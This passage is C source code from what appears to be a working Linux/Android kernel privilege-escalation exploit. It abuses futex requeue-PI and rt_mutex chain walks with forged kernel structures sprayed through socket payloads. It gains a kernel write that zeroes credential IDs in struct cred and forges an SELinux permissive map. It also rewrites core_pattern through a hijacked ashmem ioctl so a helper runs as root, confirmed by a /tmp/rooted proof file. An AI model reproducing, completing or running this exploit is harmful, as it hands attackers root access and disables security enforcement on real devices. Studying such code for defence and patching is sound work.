		fflush(stdout);
		gl_park_waiter(s, 0, park_cpu, 1);
		g_last_carrier_rc = -999;
		g_last_carrier_errno = -1;
		return -1;
	}

#if defined(GL_TEST_RT_PREEMPT) && !defined(GL_DEVICE_BUILD)
	{
		g_rt_pre_futex = 0;
		g_rt_pre_ran = 0;
		g_rt_ready = 0;
		g_rt_pre_tid = 0;
		g_rt_pre_cpu = waiter_cpu;
		pthread_t rtpt;
		if (pthread_create(&rtpt, NULL, gl_rt_preemptor, NULL) != 0) {
			printf("[gl] ABORT-RT-PREEMPT-SETUP: pthread_create\n");
			fflush(stdout);
			gl_park_waiter(s, 0, park_cpu, 1);
			return -1;
		}
		deadline = mono_ns() + 2000000000ull;
		while (!__atomic_load_n(&g_rt_ready, __ATOMIC_ACQUIRE) &&
		       mono_ns() < deadline)
			usleep(1000);
		if (!__atomic_load_n(&g_rt_ready, __ATOMIC_ACQUIRE)) {
			printf("[gl] ABORT-RT-PREEMPT-SETUP: not ready\n");
			fflush(stdout);
			gl_park_waiter(s, 0, park_cpu, 1);
			return -1;
		}
	}
#endif

	if (pthread_create(&ot, NULL, gl_owner, (void *)(long)slot) != 0) {
		if (verbose)
			printf("[gl] pthread_create(owner) failed\n");
		gl_park_waiter(s, 0, park_cpu, 1);
		g_last_carrier_rc = -999;
		g_last_carrier_errno = -1;
		return -1;
	}
	deadline = mono_ns() + 2000000000ull;
	while (!__atomic_load_n(&s->o_started, __ATOMIC_ACQUIRE) &&
	       !__atomic_load_n(&s->abort, __ATOMIC_ACQUIRE) &&
	       mono_ns() < deadline)
		usleep(1000);
	if (!__atomic_load_n(&s->o_started, __ATOMIC_ACQUIRE) ||
	    __atomic_load_n(&s->setup_err, __ATOMIC_ACQUIRE) != 0) {
		printf("[gl] ABORT-OWNER-SETUP: o_started=%d setup_err=%d\n",
		       __atomic_load_n(&s->o_started, __ATOMIC_ACQUIRE),
		       __atomic_load_n(&s->setup_err, __ATOMIC_ACQUIRE));
		fflush(stdout);
		gl_park_waiter(s, 0, park_cpu, 1);
		g_last_carrier_rc = -999;
		g_last_carrier_errno = -1;
		return -1;
	}
	usleep(60000);

	int sfd = gl_open_task_status(wtid);
	if (sfd < 0) {
		printf("[gl] ABORT-STATUS-OPEN: tid=%d errno=%d\n", wtid, errno);
		fflush(stdout);
		gl_park_waiter(s, 0, park_cpu, 1);
		g_last_carrier_rc = -999;
		g_last_carrier_errno = -1;
		return -1;
	}

	/* baseline: wait until W is sleeping in FUTEX_WAIT_REQUEUE_PI */
	struct gl_status_info base;
	memset(&base, 0, sizeof(base));
	base.state = '?';
	deadline = mono_ns() + 500000000ull;
	for (;;) {
		if (gl_read_status_fd(sfd, &base) == 0 && base.state == 'S')
			break;
		if (__atomic_load_n(&s->carrier_done, __ATOMIC_ACQUIRE))
			break;
		if (mono_ns() >= deadline)
			break;
		usleep(1000);
	}
	if (base.state != 'S' ||
	    __atomic_load_n(&s->carrier_done, __ATOMIC_ACQUIRE)) {
		printf("[gl] ABORT-BASELINE: state=%c carrier_done=%d\n",
		       base.state,
		       __atomic_load_n(&s->carrier_done, __ATOMIC_ACQUIRE));
		fflush(stdout);
		gl_park_waiter(s, 0, park_cpu, 1);
		close(sfd);
		g_last_carrier_rc = -999;
		g_last_carrier_errno = -1;
		return -1;
	}

	/* set nice -20 while W is sleeping (queued=0/running=0 -> no resched) */
	int nice_set = 0;
	if (setpriority(PRIO_PROCESS, (id_t)wtid, -20) != 0) {
		printf("[gl] ABORT-SETPRIORITY: tid=%d errno=%d\n", wtid, errno);
		fflush(stdout);
		gl_park_waiter(s, 0, park_cpu, 1);
		close(sfd);
		g_last_carrier_rc = -999;
		g_last_carrier_errno = -1;
		return -1;
	}
	nice_set = 1;

	/* read current policy/nice/flags and compute the policy-only toggle */
	struct gl_sched_attr a;
	memset(&a, 0, sizeof(a));
	a.size = sizeof(a);
	if (syscall(SYS_sched_getattr, wtid, &a, sizeof(a), 0) != 0) {
		printf("[gl] ABORT-SCHED-GETATTR: tid=%d errno=%d\n", wtid,
		       errno);
		fflush(stdout);
		gl_park_waiter(s, nice_set, park_cpu, 1);
		close(sfd);
		return -1;
	}
	if (a.sched_nice != -20 ||
	    (a.sched_policy != SCHED_OTHER && a.sched_policy != SCHED_BATCH) ||
	    (a.sched_flags & ~1ull) != 0) {
		printf("[gl] ABORT-SCHED-ATTR: tid=%d policy=%u nice=%d "
		       "flags=%#llx\n", wtid, a.sched_policy, a.sched_nice,
		       (unsigned long long)a.sched_flags);
		fflush(stdout);
		gl_park_waiter(s, nice_set, park_cpu, 1);
		close(sfd);
		return -1;
	}
	int target_policy = (a.sched_policy == SCHED_OTHER) ? SCHED_BATCH
							    : SCHED_OTHER;
	struct gl_sched_attr seta;
	memset(&seta, 0, sizeof(seta));
	seta.size = sizeof(seta);
	seta.sched_policy = (uint32_t)target_policy;
	seta.sched_flags = a.sched_flags;
	seta.sched_nice = -20;
	seta.sched_priority = 0;

	/* baseline must also show no pending signals and capture counters */
	if (gl_read_status_fd(sfd, &base) != 0 || base.state != 'S' ||
	    base.sigpnd != 0 || base.shdpnd != 0 ||
	    __atomic_load_n(&s->carrier_done, __ATOMIC_ACQUIRE)) {
		printf("[gl] ABORT-BASELINE2: state=%c sigpnd=%#llx "
		       "shdpnd=%#llx carrier_done=%d\n", base.state,
		       (unsigned long long)base.sigpnd,
		       (unsigned long long)base.shdpnd,
		       __atomic_load_n(&s->carrier_done, __ATOMIC_ACQUIRE));
		fflush(stdout);
		gl_park_waiter(s, nice_set, park_cpu, 1);
		close(sfd);
		return -1;
	}
	int oldp = (int)a.sched_policy;
	printf("[gl] waiter-armed: tid=%d main_cpu=%d waiter_cpu=%d "
	       "park_cpu=%d state=S policy=%d->%d nice=%d nv=%llu vol=%llu "
	       "guard=ok\n", wtid, main_cpu, waiter_cpu, park_cpu, oldp,
	       target_policy, -20, (unsigned long long)base.nv,
	       (unsigned long long)base.vol);
	fflush(stdout);

#if defined(GL_TEST_PRE_CARRIER_ABORT) && !defined(GL_DEVICE_BUILD)
	printf("[gl] TEST_PRE_CARRIER_ABORT: abort set while W sleeping "
	       "(before CMP)\n");
	fflush(stdout);
	__atomic_store_n(&s->abort, 1, __ATOMIC_RELEASE);
#endif

	/* explicit pre-CMP abort / early-timeout gate: never CMP, never walk */
	if (__atomic_load_n(&s->abort, __ATOMIC_ACQUIRE) ||
	    __atomic_load_n(&s->carrier_done, __ATOMIC_ACQUIRE)) {
		gl_pre_cmp_abort(s, sfd, nice_set, park_cpu);
		return -1;
	}

	/* CMP_REQUEUE_PI: expected -1/EDEADLK; only then confirm cmp_done so W
	 * is allowed to send the carrier after its 400ms timeout return. */
#ifdef GL_R9_SUPERVISOR
	__atomic_store_n(&g_cmp_started, 1, __ATOMIC_RELEASE);
#endif
	errno = 0;
	long r = fx(&g_park[slot], FUTEX_CMP_REQUEUE_PI, 1, (void *)1,
		    &g_target[slot], g_park[slot]);
	int e = errno;
	if (r != -1 || e != EDEADLK) {
		printf("[gl] ABORT-CMP: CMP_REQUEUE_PI=%ld errno=%d (%s); "
		       "expected -1/EDEADLK -- no walk\n", r, e, strerror(e));
		fflush(stdout);
		gl_park_waiter(s, nice_set, park_cpu, 1);
		close(sfd);
		g_last_carrier_rc = -999;
		g_last_carrier_errno = e;
		return -1;
	}
	__atomic_store_n(&s->cmp_done, 1, __ATOMIC_RELEASE);

	/* pure userland busy-wait for the carrier (no syscall/print here) */
	uint64_t cdeadline = mono_ns() + 3000000000ull;
	unsigned spins = 0;
	while (!__atomic_load_n(&s->carrier_done, __ATOMIC_ACQUIRE)) {
		if ((++spins & 0xffffu) == 0 && mono_ns() >= cdeadline)
			break;
	}
	if (!__atomic_load_n(&s->carrier_done, __ATOMIC_ACQUIRE)) {
		printf("[gl] ABORT-CARRIER-TIMEOUT: tid=%d\n", wtid);
		fflush(stdout);
		gl_park_waiter(s, nice_set, park_cpu, 1);
		close(sfd);
		g_last_carrier_rc = -999;
		g_last_carrier_errno = ETIMEDOUT;
		return -1;
	}
#if defined(GL_PREWALK_DELAY_MS) && !defined(GL_DEVICE_BUILD)
	if (verbose) {
		fflush(stdout);
		usleep((useconds_t)GL_PREWALK_DELAY_MS * 1000u);
	}
#endif

	/* Post-carrier fail-closed sequence.  No printf until after the walk. */
#if defined(GL_TEST_RT_PREEMPT) && !defined(GL_DEVICE_BUILD)
	{
		struct sched_param rsp;
		memset(&rsp, 0, sizeof(rsp));
		rsp.sched_priority = 1;
		errno = 0;
		if (syscall(SYS_sched_setscheduler, g_rt_pre_tid, SCHED_FIFO,
			    &rsp) != 0) {
			printf("[gl] RT-PREEMPT unavailable errno=%d "
			       "(fallback fail-closed abort)\n", errno);
			fflush(stdout);
			gl_park_waiter(s, nice_set, park_cpu, 1);
			close(sfd);
			g_last_carrier_rc = s->carrier_rc;
			g_last_carrier_errno = s->carrier_errno;
			return -1;
		}
		__atomic_store_n((int *)&g_rt_pre_futex, 1, __ATOMIC_RELEASE);
		fx((uint32_t *)&g_rt_pre_futex, FUTEX_WAKE, 1, NULL, NULL, 0);
		uint64_t rdeadline = mono_ns() + 1000000000ull;
		while (!__atomic_load_n(&g_rt_pre_ran, __ATOMIC_ACQUIRE) &&
		       mono_ns() < rdeadline)
			;
		if (!__atomic_load_n(&g_rt_pre_ran, __ATOMIC_ACQUIRE)) {
			printf("[gl] RT-PREEMPT preemptor did not run -> "
			       "fail-closed abort\n");
			fflush(stdout);
			gl_park_waiter(s, nice_set, park_cpu, 1);
			close(sfd);
			g_last_carrier_rc = s->carrier_rc;
			g_last_carrier_errno = s->carrier_errno;
			return -1;
		}
	}
#endif

	struct gl_sched_attr a2;
	memset(&a2, 0, sizeof(a2));
	a2.size = sizeof(a2);
	if (syscall(SYS_sched_getattr, wtid, &a2, sizeof(a2), 0) != 0) {
		printf("[gl] waiter-guard FAIL reason=getattr errno=%d "
		       "guard=fail\n", errno);
		fflush(stdout);
		gl_park_waiter(s, nice_set, park_cpu, 1);
		close(sfd);
		g_last_carrier_rc = s->carrier_rc;
		g_last_carrier_errno = s->carrier_errno;
		return -1;
	}
	if (a2.sched_nice != -20 ||
	    (a2.sched_policy != SCHED_OTHER && a2.sched_policy != SCHED_BATCH) ||
	    (a2.sched_flags & ~1ull) != 0) {
		printf("[gl] waiter-guard FAIL reason=attr policy=%u nice=%d "
		       "flags=%#llx guard=fail\n", a2.sched_policy,
		       a2.sched_nice, (unsigned long long)a2.sched_flags);
		fflush(stdout);
		gl_park_waiter(s, nice_set, park_cpu, 1);
		close(sfd);
		g_last_carrier_rc = s->carrier_rc;
		g_last_carrier_errno = s->carrier_errno;
		return -1;
	}
	target_policy = (a2.sched_policy == SCHED_OTHER) ? SCHED_BATCH
							 : SCHED_OTHER;
	memset(&seta, 0, sizeof(seta));
	seta.size = sizeof(seta);
	seta.sched_policy = (uint32_t)target_policy;
	seta.sched_flags = a2.sched_flags;
	seta.sched_nice = -20;
	seta.sched_priority = 0;

#ifdef GL_CARRIER_MCAST
	int carrier_ok = (s->carrier_rc == -1 &&
			  s->carrier_errno == EADDRNOTAVAIL);
	const char *expected = "rc=-1 errno=EADDRNOTAVAIL";
#else
	int carrier_ok = (s->carrier_rc == 0);
	const char *expected = "rc=0";
#endif
	if (!carrier_ok) {
		printf("[gl] carrier FAILED tid=%d rc=%d errno=%d "
		       "(expected %s); NOT triggering the walk\n",
		       wtid, s->carrier_rc, s->carrier_errno, expected);
		fflush(stdout);
		gl_park_waiter(s, nice_set, park_cpu, 1);
		close(sfd);
		g_last_carrier_rc = s->carrier_rc;
		g_last_carrier_errno = s->carrier_errno;
		return -1;
	}

	/* LAST syscall before sched_setattr: pread status and compare guard. */
	struct gl_status_info post;
	memset(&post, 0, sizeof(post));
	int post_ok = (gl_read_status_fd(sfd, &post) == 0 &&
		       post.state == 'R' && post.sigpnd == 0 &&
		       post.shdpnd == 0 && post.vol == base.vol &&
		       post.nv == base.nv);

	if (!post_ok) {
		printf("[gl] waiter-guard FAIL reason=nv/vol/state/sig "
		       "state=%c nv=%llu->%llu vol=%llu->%llu sigpnd=%#llx "
		       "shdpnd=%#llx guard=fail\n", post.state,
		       (unsigned long long)base.nv,
		       (unsigned long long)post.nv,
		       (unsigned long long)base.vol,
		       (unsigned long long)post.vol,
		       (unsigned long long)post.sigpnd,
		       (unsigned long long)post.shdpnd);
		fflush(stdout);
		gl_park_waiter(s, nice_set, park_cpu, 1);
		close(sfd);
		g_last_carrier_rc = s->carrier_rc;
		g_last_carrier_errno = s->carrier_errno;
		return -1;
	}

	if (g_carrier_only) {
		printf("[gl] CARRIER-ONLY carrier landed on tid %d "
		       "(carrier_rc=%d errno=%d)\n", wtid, s->carrier_rc,
		       s->carrier_errno);
		fflush(stdout);
		g_last_carrier_rc = s->carrier_rc;
		g_last_carrier_errno = s->carrier_errno;
		gl_park_waiter(s, nice_set, park_cpu, 1);
		close(sfd);
		return 1;
	}

	/* The very next syscall: sched_setattr(w_tid) triggers
	 * rt_mutex_adjust_pi() and the walk.  No log/syscall in between. */
	errno = 0;
	long sr = syscall(SYS_sched_setattr, wtid, &seta, 0);
	int serr = errno;
	/* The walk has returned: let W run the sink-lock to clear its stale
	 * pi_blocked_on (see gl_waiter_park). */
	__atomic_store_n(&s->walk_done, 1, __ATOMIC_RELEASE);

	printf("[gl] sched_setattr(tid %d, policy %d->%d nice %d)=%ld "
	       "errno=%d carrier_rc=%d carrier_errno=%d waiter_guard="
	       "nv=%llu->%llu vol=%llu->%llu guard=ok\n",
	       wtid, (int)a2.sched_policy, target_policy, -20, sr, serr,
	       s->carrier_rc, s->carrier_errno,
	       (unsigned long long)base.nv, (unsigned long long)post.nv,
	       (unsigned long long)base.vol, (unsigned long long)post.vol);
	if (sr != 0)
		printf("[gl] write FAILED: sched_setattr refused (errno=%d)\n",
		       serr);
	else
		printf("[gl] carrier landed on tid %d; walk completed\n", wtid);
	fflush(stdout);

	g_last_carrier_rc = s->carrier_rc;
	g_last_carrier_errno = s->carrier_errno;
	gl_park_waiter(s, nice_set, park_cpu, 1);
	if (sfd >= 0)
		close(sfd);
	return sr == 0 ? 0 : -1;
}

int gl_write(uint64_t fake_lock, uint64_t fake_task, uint64_t target,
	     uint64_t value, int hwlog_fd, int verbose)
{
	return gl_write_common(fake_lock, fake_task, value, 0, target,
			       hwlog_fd, verbose);
}

/* Zero 8 bytes at `addr` using the rb_erase collateral store.
 *
 * Forge the waiter with rb_left = rb_right = NULL and
 * __rb_parent_color = addr - 8.  __rb_erase_augmented() takes the
 * `if (!tmp)` branch (tmp = rb_left = 0, child = rb_right = 0):
 *   parent = __rb_parent(addr - 8) = addr - 8   (non-NULL!)
 *   __rb_change_child(node, NULL, parent, root)
 * reads parent->rb_left at addr + 8 and, when it is not the stale waiter
 * pointer, writes parent->rb_right = NULL -> *(u64 *)addr = 0.
 * Because parent is non-NULL, root->rb_node stays NULL and the following
 * rt_mutex_enqueue() rebuilds the tree cleanly.  `pc = addr - 8` is 4-byte
 * aligned (and its low 2 bits are 0), so its colour bit is 0 (RB_RED) and
 * rebalance is NULL.
 *
 * Route A (diag build): allow 4-byte aligned targets so a single 8-byte zero
 * can clear (uid,gid), (sgid,euid) or (egid,fsuid) inside struct cred while
 * leaving fsgid (offset 32) intact.  The rbtree reads/writes at addr+8 and
 * addr are plain unaligned 8-byte loads/stores, which arm64 permits on
 * normal memory (SCTLR_EL1.A is clear in Linux).
 */
int gl_write_zero8(uint64_t fake_lock, uint64_t fake_task, uint64_t addr,
		   int hwlog_fd, int verbose)
{
	if (addr < 0xffff000000000000ull || addr == 0 || (addr & 3u) != 0) {
		if (verbose)
			printf("[gl] gl_write_zero8: bad addr %#llx "
			       "(need canonical, 4-byte aligned)\n",
			       (unsigned long long)addr);
		return -1;
	}
	return gl_write_common(fake_lock, fake_task, addr - 8, 0, 0,
			       hwlog_fd, verbose);
}

int gl_last_carrier_rc(void)
{
	return g_last_carrier_rc;
}

int gl_last_carrier_errno(void)
{
	return g_last_carrier_errno;
}

/* ---- escalation ------------------------------------------------------- */

static int write_all(int fd, const void *buf, size_t len)
{
	const char *p = buf;
	while (len) {
		ssize_t n = write(fd, p, len);
		if (n <= 0)
			return -1;
		p += n;
		len -= (size_t)n;
	}
	return 0;
}

static int read_file(const char *path, char *buf, size_t len)
{
	int fd = open(path, O_RDONLY | O_CLOEXEC);
	if (fd < 0)
		return -1;
	ssize_t n = read(fd, buf, len - 1);
	close(fd);
	if (n < 0)
		return -1;
	buf[n] = 0;
	return (int)n;
}

/* Runs as uid 0, started by the kernel as the core-dump pipe handler. */
int gl_helper_main(const char *proof)
{
	char status[2048] = {0};
	read_file("/proc/self/status", status, sizeof(status));

	int fd = open(proof, O_WRONLY | O_CREAT | O_TRUNC, 0644);
	if (fd < 0)
		fd = open("/tmp/rooted", O_WRONLY | O_CREAT | O_TRUNC, 0644);
	if (fd >= 0) {
		char line[256];
		int n = snprintf(line, sizeof(line),
				 "MARK_CORE_RAN uid=%d euid=%d\n", (int)getuid(),
				 (int)geteuid());
		write_all(fd, line, (size_t)n);
		const char *caps = strstr(status, "CapEff:");
		if (caps) {
			const char *nl = strchr(caps, '\n');
			if (nl)
				write_all(fd, caps, (size_t)(nl - caps + 1));
		}
		const char *uidl = strstr(status, "Uid:");
		if (uidl) {
			const char *nl = strchr(uidl, '\n');
			if (nl)
				write_all(fd, uidl, (size_t)(nl - uidl + 1));
		}
		close(fd);
	}
	return 0;
}

int gl_escalate(uint64_t core_pattern, uint64_t store_gadget,
		const char *helper_path, int verbose)
{
	(void)store_gadget;

	int fd = open("/dev/ashmem", O_RDWR | O_CLOEXEC);
	if (fd < 0)
		fd = open("/dev/ashmem", O_RDONLY | O_CLOEXEC);
	if (fd < 0) {
		printf("[gl] open /dev/ashmem: %s\n", strerror(errno));
		return -1;
	}
	if (verbose)
		printf("[gl] /dev/ashmem fd=%d (f_op is ours if the write landed)\n",
		       fd);

	char pat[32];
	int n = snprintf(pat, sizeof(pat), "|%s h", helper_path);
	if (verbose)
		printf("[gl] core_pattern <- '%s' (%d bytes)\n", pat, n);

	/* unlocked_ioctl is now "str x1, [x2]; ret", so ioctl(fd, w, a) stores
	 * the zero-extended w at a.  Four bytes at a time, ascending, so the
	 * zero half of each store is overwritten by the next one. */
	for (int i = 0; i < n; i += 4) {
		uint32_t word = 0;
		int chunk = n - i >= 4 ? 4 : n - i;
		memcpy(&word, pat + i, (size_t)chunk);
		errno = 0;
		long r = ioctl(fd, word, (unsigned long)(core_pattern + i));
		printf("[gl] ioctl(%#x, %#llx) -> %ld errno=%d\n", word,
		       (unsigned long long)(core_pattern + i), r, errno);
	}
	close(fd);

	char now[256] = {0};
	if (read_file("/proc/sys/kernel/core_pattern", now, sizeof(now)) > 0) {
		if (verbose)
			printf("[gl] core_pattern now = '%s'\n", now);
		if (strncmp(now, pat, (size_t)n) != 0) {
			if (verbose)
				printf("[gl] core_pattern was NOT rewritten\n");
			return -1;
		}
	}

	int lim = open("/proc/sys/kernel/core_pipe_limit", O_WRONLY | O_CLOEXEC);
	if (lim >= 0) {
		write_all(lim, "16", 2);
		close(lim);
	}

	unlink("/tmp/rooted");
	pid_t p = fork();
	if (p == 0) {
		/* A real fault in an ordinary process: dumpable matters, because
		 * setuid() clears it and do_coredump() then refuses. */
		prctl(PR_SET_DUMPABLE, 1, 0, 0, 0);
		struct rlimit rl = { RLIM_INFINITY, RLIM_INFINITY };
		setrlimit(RLIMIT_CORE, &rl);
		signal(SIGSEGV, SIG_DFL);
		*(volatile int *)0x12345000 = 1;
		_exit(0);
	}
	int st = 0;
	if (p > 0)
		waitpid(p, &st, 0);
	if (verbose)
		printf("[gl] victim status=%d sig=%d\n", st,
		       WIFSIGNALED(st) ? WTERMSIG(st) : -1);

	for (int i = 0; i < 60; i++) {
		if (access("/tmp/rooted", F_OK) == 0)
			break;
		usleep(100000);
	}
	char proof[512] = {0};
	if (read_file("/tmp/rooted", proof, sizeof(proof)) > 0) {
		printf("[gl] RESULT: kernel ran the helper as uid 0\n%s", proof);
		return strstr(proof, "uid=0") ? 0 : -1;
	}
	if (verbose)
		printf("[gl] RESULT: no proof file\n");
	return -1;
}

/* ---- misc ------------------------------------------------------------- */

/* Look one symbol up in a plain "addr type name" file of the same shape as
 * /proc/kallsyms.  This is how the device build gets its five addresses: on the
 * device /proc/kallsyms is denied to uid 2000, so they have to be supplied from
 * outside (a root shell after boot, or <System.map> plus the runtime slide). */
static int gl_ksym_file(const char *path, const char *name, uint64_t *out)
{
	FILE *f = fopen(path, "r");
	char sym[160], type;
	unsigned long long addr;
	int rc = -1;

	if (!f)
		return -1;
	while (fscanf(f, "%llx %c %159s", &addr, &type, sym) == 3) {
		if (strcmp(sym, name) == 0) {
			*out = (uint64_t)addr;
			rc = 0;
			break;
		}
	}
	fclose(f);
	return rc;
}

int gl_ksym(const char *name, uint64_t *out)
{
#ifdef GL_SYMS_FILE_DEFAULT
	if (gl_ksym_file(GL_SYMS_FILE_DEFAULT, name, out) == 0)
		return 0;
#endif
	const char *envf = getenv("GL_SYMS_FILE");
	if (envf && gl_ksym_file(envf, name, out) == 0)
		return 0;
#ifdef GL_NO_KALLSYMS
	(void)name;
	(void)out;
	return -1;
#else
	FILE *f = fopen("/proc/kallsyms", "r");
	if (!f)
		return -1;
	char sym[160];
	char type;
	unsigned long long addr;
	int rc = -1;
	while (fscanf(f, "%llx %c %159s", &addr, &type, sym) == 3) {
		if (strcmp(sym, name) == 0) {
			*out = (uint64_t)addr;
			rc = 0;
			break;
		}
	}
	fclose(f);
	return rc;
#endif
}

int gl_make_ashmem_node(char *path, size_t path_len)
{
	FILE *f = fopen("/proc/misc", "r");
	if (!f)
		return -1;
	int minor, found = -1;
	char name[128];
	while (fscanf(f, "%d %127s", &minor, name) == 2) {
		if (strcmp(name, "ashmem") == 0) {
			found = minor;
			break;
		}
	}
	fclose(f);
	if (found < 0)
		return -1;
	snprintf(path, path_len, "/dev/ashmem");
	unlink(path);
	if (mknod(path, S_IFCHR | 0666, makedev(10, found)) != 0)
		return -1;
	/* mknod() applies the process umask, and the attacker is not the owner,
	 * so force the mode the device node has on a real system. */
	return chmod(path, 0666);
}

/* ---- R6 compact template -------------------------------------------------
 * Single 4KB page layout used by the AF_UNIX stream capture:
 *   T at S+0; pairs at S+0x160 + i*0x80 (lock +0x00, W0 +0x20);
 *   PRV target at S+0x700; all remaining bytes zero.
 * The payload is a 36544-byte stream datagram: bytes[3776..36543] land in the
 * order-3 frag block, so the page at block base S holds payload offset 3776.
 * We replicate the 0xA00 template at every 4KB boundary inside the frag plus
 * at offset 0 (harmless linear-head copy). */
_Static_assert(GL_CAPTURE_PAIR == 10,
	       "R8 template/invariant: only pair 10 (GL_CAPTURE_PAIR) may have owner=S");

static void r6_compact_tpl_init(uint8_t tpl[0xA00], uint64_t S)
{
	memset(tpl, 0, 0xA00);
	put32(tpl + 0x18, 0);		/* state = TASK_RUNNING */
	put32(tpl + 0x28, 0x100);	/* usage */
	put32(tpl + 0x6c, 0);		/* vip_prio */
	put32(tpl + 0x11c, 0);		/* cpu */
	put32(tpl + 0x13c, 0);		/* on_rq */
	put32(tpl + 0x140, 140);	/* prio (SCHED_NORMAL) */
	put32(tpl + 0x148, 90);		/* normal_prio */
	put64(tpl + 0x150, S + 0x700);	/* sched_class sentinel PRV */

#ifdef GL_CHAIN_ROUTE_A_PERMISSIVE
	/* A2: forged policydb.permissive_map node at S+GL_PERM_NODE_OFF.
	 * maps[0] is left 0 on purpose: W1's rb_erase collateral store writes
	 * parent->rb_right (node+8) with &policydb.permissive_map.node, because
	 * parent->rb_left (node+16 = maps[1]) never equals the forged waiter
	 * pointer.  maps[1] is what makes the wanted types permissive. */
	_Static_assert(GL_PERM_NODE_OFF >= 0x160 + GL_PAIR_COUNT * 0x80,
		       "A2 node overlaps the fake pair area");
	_Static_assert(GL_PERM_NODE_OFF >= 0x720,
		       "A2 node overlaps the PRV / bootid-restore area");
	_Static_assert(GL_PERM_NODE_OFF + 64 <= 0xA00,
		       "A2 node does not fit in the 0xA00 template");
	_Static_assert(GL_PERM_VALUE_OFF >= 0x720 &&
		       GL_PERM_VALUE_OFF + 0x18 <= 0xA00,
		       "A2 value target (+8/+16) outside free template space");
	{
		uint8_t *n = tpl + GL_PERM_NODE_OFF;
		memset(n, 0, 64);
		put64(n + 0x00, 0);			/* next = NULL */
		put64(n + 0x08, 0);			/* maps[0]: overwritten by W1 */
		put64(n + 0x10, GL_PERM_MAPS1);		/* maps[1] */
		put32(n + 0x38, GL_PERM_STARTBIT);	/* startbit */
	}
#endif

	for (int i = 0; i < GL_PAIR_COUNT; i++) {
		size_t off = 0x160 + (size_t)i * 0x80;
		uint8_t *lk = tpl + off;
		uint8_t *w = lk + 0x20;
		uint64_t lka = S + off;
		uint64_t wa = lka + 0x20;
		put32(lk + 0x00, 0);		/* wait_lock */
		put64(lk + 0x08, 0);		/* waiters.rb_node */
		put64(lk + 0x10, wa);		/* rb_leftmost = W0 */
		put64(lk + 0x18, (i == GL_CAPTURE_PAIR) ? S : 0); /* owner */
		memset(w, 0, 0x60);
		put64(w + 0x38, lka);		/* waiter->lock */
		put32(w + 0x50, 0);		/* waiter->prio */
	}
}

static void r6_compact_page_out(struct gl_page *out, uint64_t S)
{
	if (!out)
		return;
	memset(out, 0, sizeof(*out));
	out->base = S;
	out->task = S;
	out->lock = S + 0x160;
	out->waiter = S + 0x180;
	out->fops = S + 0x200;
	for (int i = 0; i < GL_PAIR_COUNT; i++) {
		size_t off = 0x160 + (size_t)i * 0x80;
		out->locks[i] = S + off;
		out->waiters[i] = S + off + 0x20;
	}
}

void gl_build_page_compact(uint8_t *payload, size_t payload_len, uint64_t S,
			   struct gl_page *out)
{
	uint8_t tpl[0xA00];
	r6_compact_tpl_init(tpl, S);

	if (payload_len > 0)
		memset(payload, 0, payload_len);
	/* Optional copy in the stream head linear area (never the captured frag). */
	if (payload_len >= sizeof(tpl))
		memcpy(payload, tpl, sizeof(tpl));
	/* 36544-byte stream: bytes[3776..36543] land at frag base S.  Replicate the
	 * template at each 4 KiB page of that frag block; do NOT copy at generic
	 * 4096-multiples (those would land at S+320 and corrupt page 0). */
	for (int i = 0; i < 8; i++) {
		size_t off = 3776 + (size_t)i * 4096;
		if (off + sizeof(tpl) <= payload_len)
			memcpy(payload + off, tpl, sizeof(tpl));
	}

	r6_compact_page_out(out, S);
}

void gl_build_obj_template(uint8_t *payload, size_t payload_len, uint64_t S,
			   struct gl_page *out)
{
	if (!payload || payload_len < 0xA00)
		return;
	memset(payload, 0, payload_len);
	uint8_t tpl[0xA00];
	r6_compact_tpl_init(tpl, S);
	memcpy(payload, tpl, sizeof(tpl));
	r6_compact_page_out(out, S);
}
